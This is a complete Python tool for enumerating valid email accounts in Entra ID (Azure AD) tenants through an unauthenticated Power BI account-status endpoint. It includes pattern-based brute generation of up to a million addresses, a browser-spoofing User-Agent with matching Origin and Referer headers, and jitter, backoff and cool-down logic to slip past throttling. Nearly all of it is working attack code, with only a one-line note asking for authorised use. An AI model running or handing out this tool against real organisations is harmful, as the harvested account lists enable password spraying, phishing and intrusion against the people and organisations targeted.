#!/usr/bin/env python3
"""
pbi_enum.py - Check which email addresses exist in an Entra ID (Azure AD)
tenant via Power BI's unauthenticated account-status endpoint.

Technique: https://labs.sra.io/posts/powerbi_enum/
  POST https://api.powerbi.com/AADRedirect/public/email/accountStatus
       {"emailAddress": "user@org.com"}
  200 {"accountExists":true}           -> VALID
  404 (empty)                          -> INVALID (no such user)
  500 AADEmailAccountStatusFailed      -> org/tenant not found

No login attempt is made, so there is no lockout risk. Use only against
organizations you are authorized to test.

Features
  * Random jitter between requests (default 0.5-3.0 s)
  * Short request timeout (default 3 s) with retries
  * Exponential backoff + jitter on timeouts, 429/503 and connection errors;
    honors Retry-After; long cool-down after repeated throttling; aborts if
    the endpoint stays unhealthy
  * Valid addresses written (and flushed) to their own file as they're found
  * Every result logged to a CSV; --resume skips addresses already checked
  * Domains that return "org not found" are skipped for the rest of the run
  * Per-domain canary: checks a random nonexistent address first, so a
    domain that answers "valid" for everything is flagged instead of
    filling your output with false positives
  * --proxy for Burp etc., custom User-Agent, Ctrl-C prints a summary

Examples
  ./pbi_enum.py emails.txt
  ./pbi_enum.py emails.txt -o valid.txt --log results.csv --resume
  ./pbi_enum.py emails.txt --min-delay 2 --max-delay 6 --proxy http://127.0.0.1:8080
  ./pbi_enum.py --pattern 'f{n:06d}@exampleorg.com' --range 0-999999 -o valid.txt
  ./pbi_enum.py --pattern 'f{n}@exampleorg.com' --range 000000-999999 --resume
"""

import argparse
import csv
import json
import random
import re
import socket
import ssl
import string
import sys
import time
import urllib.error
import urllib.request
from collections import Counter
from datetime import datetime, timezone
from pathlib import Path

DEFAULT_URL = "https://api.powerbi.com/AADRedirect/public/email/accountStatus"
DEFAULT_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
EMAIL_RE = re.compile(r"^[^@\s]+@[^@\s]+\.[^@\s]+$")
RETRY_STATUSES = {408, 425, 429, 502, 503, 504}

VALID, INVALID, NO_ORG, ERROR = "VALID", "INVALID", "NO_ORG", "ERROR"


class Throttled(Exception):
    def __init__(self, reason, retry_after=None):
        super().__init__(reason)
        self.retry_after = retry_after


def fmt_dur(s):
    if s < 90:
        return f"{s:.0f}s"
    if s < 5400:
        return f"{s / 60:.1f} min"
    if s < 172800:
        return f"{s / 3600:.1f} h"
    return f"{s / 86400:.1f} days"


def log(msg, color=""):
    colors = {"g": "\033[32m", "r": "\033[31m", "y": "\033[33m", "d": "\033[2m"}
    if color and sys.stderr.isatty():
        msg = f"{colors[color]}{msg}\033[0m"
    print(f"[{datetime.now():%H:%M:%S}] {msg}", file=sys.stderr, flush=True)


class Checker:
    def __init__(self, args):
        self.a = args
        handlers = []
        if args.proxy:
            handlers.append(urllib.request.ProxyHandler({"http": args.proxy, "https": args.proxy}))
            if args.insecure:
                ctx = ssl.create_default_context()
                ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
                handlers.append(urllib.request.HTTPSHandler(context=ctx))
        else:
            handlers.append(urllib.request.ProxyHandler({}))  # ignore env proxies

        # Don't follow redirects - a redirect is an unexpected answer, not a result.
        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k):
                return None
        handlers.append(NoRedirect)
        self.opener = urllib.request.build_opener(*handlers)
        self.consecutive_throttles = 0
        self.unreliable = set()  # domains that said VALID for a random address

    def _request(self, email):
        """One HTTP attempt. Returns (status, body). Raises Throttled on retryable failure."""
        req = urllib.request.Request(
            self.a.url,
            data=json.dumps({"emailAddress": email}).encode(),
            method="POST",
            headers={
                "Content-Type": "application/json",
                "Origin": "https://app.powerbi.com",
                "Referer": "https://app.powerbi.com/",
                "Accept": "application/json, text/plain, */*",
                "User-Agent": self.a.user_agent,
            },
        )
        try:
            with self.opener.open(req, timeout=self.a.timeout) as r:
                return r.status, r.read().decode(errors="replace")
        except urllib.error.HTTPError as e:
            body = e.read().decode(errors="replace")
            if e.code in RETRY_STATUSES:
                ra = e.headers.get("Retry-After")
                raise Throttled(f"HTTP {e.code}", float(ra) if ra and ra.isdigit() else None)
            return e.code, body
        except (socket.timeout, TimeoutError):
            raise Throttled(f"no response within {self.a.timeout}s")
        except urllib.error.URLError as e:
            if isinstance(e.reason, (socket.timeout, TimeoutError)):
                raise Throttled(f"no response within {self.a.timeout}s")
            raise Throttled(f"connection error: {e.reason}")
        except (ConnectionError, ssl.SSLError) as e:
            raise Throttled(f"connection error: {e}")

    @staticmethod
    def classify(status, body):
        if status == 200:
            try:
                if json.loads(body).get("accountExists") is True:
                    return VALID, ""
            except (json.JSONDecodeError, AttributeError):
                pass
            return ERROR, f"200 with unexpected body: {body[:120]!r}"
        if status == 404:
            return INVALID, ""
        if status == 500 and "AADEmailAccountStatusFailed" in body:
            return NO_ORG, ""
        return ERROR, f"HTTP {status}: {body[:120]!r}"

    def check(self, email):
        """Check one address with retries/backoff. Returns (result, detail, status)."""
        for attempt in range(1, self.a.retries + 2):
            try:
                status, body = self._request(email)
                self.consecutive_throttles = 0
                result, detail = self.classify(status, body)
                return result, detail, status
            except Throttled as t:
                self.consecutive_throttles += 1
                if self.consecutive_throttles >= self.a.abort_after:
                    raise SystemExit(
                        f"[!] {self.consecutive_throttles} throttled/failed requests in a row "
                        f"- endpoint looks blocked or down. Stopping. Re-run with --resume later.")
                if self.consecutive_throttles % self.a.cooldown_after == 0:
                    wait = self.a.cooldown
                    log(f"{t} - {self.consecutive_throttles} in a row, cooling down {wait:.0f}s", "y")
                elif t.retry_after:
                    wait = min(t.retry_after, self.a.max_backoff)
                    log(f"{t} - server says Retry-After {wait:.0f}s", "y")
                else:
                    wait = min(self.a.backoff * 2 ** (attempt - 1), self.a.max_backoff)
                    wait *= random.uniform(0.8, 1.3)
                    log(f"{t} on {email} - retry {attempt}/{self.a.retries} in {wait:.1f}s", "y")
                if attempt > self.a.retries:
                    break
                time.sleep(wait)
        return ERROR, "gave up after retries", None


def load_emails(path):
    seen, out, bad = set(), [], 0
    for line in Path(path).read_text(errors="replace").splitlines():
        e = line.strip().strip(",;\"'<>").lower()
        if not e or e.startswith("#"):
            continue
        if not EMAIL_RE.match(e):
            bad += 1
            continue
        if e not in seen:
            seen.add(e)
            out.append(e)
    if bad:
        log(f"Skipped {bad} line(s) that don't look like email addresses", "d")
    return out


def load_done(log_path):
    done = {}
    if log_path and Path(log_path).is_file():
        with open(log_path, newline="") as f:
            for row in csv.DictReader(f):
                if row.get("result") in (VALID, INVALID, NO_ORG):
                    done[row["email"]] = row["result"]
    return done


def random_local():
    return "zz" + "".join(random.choices(string.ascii_lowercase + string.digits, k=14))


def parse_range(spec):
    """'0-999999' or '000000-999999' -> (start, end, pad_width)."""
    m = re.match(r"\s*(\d+)\s*-\s*(\d+)\s*$", spec or "")
    if not m:
        raise SystemExit("[!] --range must look like START-END, e.g. 0-999999")
    lo_s, hi_s = m.group(1), m.group(2)
    lo, hi = int(lo_s), int(hi_s)
    if hi < lo:
        raise SystemExit("[!] --range END must be >= START")
    return lo, hi, max(len(lo_s), len(hi_s))


def gen_emails(pattern, lo, hi, width):
    """Yield lowercased addresses from pattern over [lo, hi]."""
    if "{n" not in pattern:
        raise SystemExit("[!] --pattern must contain {n} (the number placeholder)")
    plain = "{n}" in pattern
    for n in range(lo, hi + 1):
        if plain:
            yield pattern.replace("{n}", str(n).zfill(width)).lower()
        else:
            try:
                yield pattern.format(n=n).lower()
            except (KeyError, ValueError, IndexError):
                raise SystemExit(f"[!] Bad --pattern format spec: {pattern!r}")


def build_source(args):
    """Return (iterable_of_emails, total_count_or_None)."""
    if args.pattern:
        if not args.rng:
            raise SystemExit("[!] --pattern needs --range (e.g. --range 0-999999)")
        lo, hi, width = parse_range(args.rng)
        return gen_emails(args.pattern, lo, hi, width), hi - lo + 1
    if not args.emails:
        raise SystemExit("[!] Give an email file, or --pattern with --range.")
    emails = load_emails(args.emails)
    return emails, len(emails)


def main():
    ap = argparse.ArgumentParser(
        description="Power BI account-status email enumeration with jitter and backoff.",
        formatter_class=argparse.RawDescriptionHelpFormatter, epilog=__doc__.split("Examples")[1])
    ap.add_argument("emails", nargs="?", help="File with one email address per line "
                    "(omit when using --pattern)")
    ap.add_argument("--pattern", help="Generate addresses instead of reading a file. "
                    "Use {n} for the number, e.g. 'f{n}@exampleorg.com'. "
                    "Pad with a format spec ('f{n:06d}@...') or leading zeros in --range")
    ap.add_argument("--range", dest="rng", metavar="START-END",
                    help="Number range for --pattern, e.g. 0-999999 or 000000-999999")
    ap.add_argument("-o", "--output", default="valid_emails.txt", help="Valid addresses (default: valid_emails.txt)")
    ap.add_argument("--log", default="pbi_results.csv", help="CSV of every result (default: pbi_results.csv)")
    ap.add_argument("--resume", action="store_true", help="Skip addresses already resolved in --log")
    ap.add_argument("--min-delay", type=float, default=0.5, help="Min jitter between requests, s (default 0.5)")
    ap.add_argument("--max-delay", type=float, default=3.0, help="Max jitter between requests, s (default 3.0)")
    ap.add_argument("--timeout", type=float, default=3.0, help="Request timeout, s (default 3)")
    ap.add_argument("--retries", type=int, default=4, help="Retries per address on timeout/throttle (default 4)")
    ap.add_argument("--backoff", type=float, default=5.0, help="First backoff wait, s; doubles each retry (default 5)")
    ap.add_argument("--max-backoff", type=float, default=120.0, help="Cap on a single backoff wait, s (default 120)")
    ap.add_argument("--cooldown-after", type=int, default=5, help="Consecutive throttles before a long cool-down (default 5)")
    ap.add_argument("--cooldown", type=float, default=300.0, help="Cool-down length, s (default 300)")
    ap.add_argument("--abort-after", type=int, default=15, help="Consecutive throttles before giving up (default 15)")
    ap.add_argument("--no-canary", action="store_true", help="Skip the per-domain false-positive check")
    ap.add_argument("--proxy", help="HTTP(S) proxy, e.g. http://127.0.0.1:8080")
    ap.add_argument("-k", "--insecure", action="store_true", help="Don't verify TLS (only with --proxy)")
    ap.add_argument("-A", "--user-agent", default=DEFAULT_UA)
    ap.add_argument("--url", default=DEFAULT_URL, help=argparse.SUPPRESS)  # for testing
    args = ap.parse_args()
    if args.min_delay > args.max_delay:
        ap.error("--min-delay must be <= --max-delay")

    source, total = build_source(args)
    done = load_done(args.log) if args.resume else {}
    if done:
        log(f"Resuming: {len(done):,} address(es) already recorded will be skipped")

    remaining = max(total - len(done), 0)
    if remaining == 0:
        log("Nothing to do.")
        return
    est = remaining * (args.min_delay + args.max_delay) / 2
    log(f"Checking up to {remaining:,} address(es), ~{fmt_dur(est)} at current jitter")

    checker = Checker(args)
    counts = Counter()
    dead_domains, canaried = set(), set()
    # Domains already known dead from a previous run
    dead_domains |= {e.split("@")[1] for e, r in done.items() if r == NO_ORG}

    new_log = not Path(args.log).is_file() or Path(args.log).stat().st_size == 0
    logf = open(args.log, "a", newline="")
    writer = csv.writer(logf)
    if new_log:
        writer.writerow(["timestamp", "email", "result", "http_status", "detail"])
    validf = open(args.output, "a")

    def record(email, result, status, detail=""):
        writer.writerow([datetime.now(timezone.utc).isoformat(timespec="seconds"),
                         email, result, status or "", detail])
        logf.flush()

    first = True

    def pause():
        nonlocal first
        if not first:
            time.sleep(random.uniform(args.min_delay, args.max_delay))
        first = False

    total_str = f"{total:,}"
    try:
        for i, email in enumerate(source, 1):
            if email in done:
                counts["SKIP"] += 1
                continue
            domain = email.split("@", 1)[1] if "@" in email else ""
            prefix = f"({i:,}/{total_str})"

            if domain in dead_domains:
                counts[NO_ORG] += 1
                record(email, NO_ORG, None, "skipped: domain has no tenant")
                continue

            if not args.no_canary and domain not in canaried:
                canaried.add(domain)
                pause()
                canary = f"{random_local()}@{domain}"
                res, detail, _ = checker.check(canary)
                if res == NO_ORG:
                    log(f"{domain}: no tenant found - skipping its addresses", "r")
                    dead_domains.add(domain)
                    counts[NO_ORG] += 1
                    record(email, NO_ORG, 500, "domain has no tenant (canary)")
                    continue
                if res == VALID:
                    log(f"{domain}: random address {canary} reported VALID - results for "
                        f"this domain are unreliable (catch-all?). Marking them in the log.", "y")
                    checker.unreliable.add(domain)
                elif res == ERROR:
                    log(f"{domain}: canary check failed ({detail}) - continuing anyway", "y")

            pause()
            result, detail, status = checker.check(email)
            unreliable = domain in checker.unreliable
            if unreliable and result == VALID:
                detail = "domain answered VALID for a random address"

            if result == NO_ORG:
                dead_domains.add(domain)
                log(f"{prefix} {email}: no tenant for {domain} - skipping its other addresses", "r")
            elif result == VALID:
                tag = " (UNRELIABLE)" if unreliable else ""
                log(f"{prefix} {email}: VALID{tag}", "g")
                if not unreliable:
                    validf.write(email + "\n")
                    validf.flush()
                    print(email, flush=True)
            elif result == INVALID:
                log(f"{prefix} {email}: invalid", "d")
            else:
                log(f"{prefix} {email}: ERROR {detail}", "r")

            counts[result] += 1
            record(email, result, status, detail)

    except KeyboardInterrupt:
        log("Interrupted - progress saved; re-run with --resume to continue", "y")
    except SystemExit as e:
        log(str(e), "r")
    finally:
        logf.close()
        validf.close()
        skipped = f" skipped={counts['SKIP']:,}" if counts["SKIP"] else ""
        log(f"Done. valid={counts[VALID]:,} invalid={counts[INVALID]:,} "
            f"no_tenant={counts[NO_ORG]:,} errors={counts[ERROR]:,}{skipped}")
        log(f"Valid -> {args.output}   Full log -> {args.log}")
        if counts[ERROR]:
            log("Addresses with errors weren't marked done; --resume will retry them.", "y")


if __name__ == "__main__":
    main()
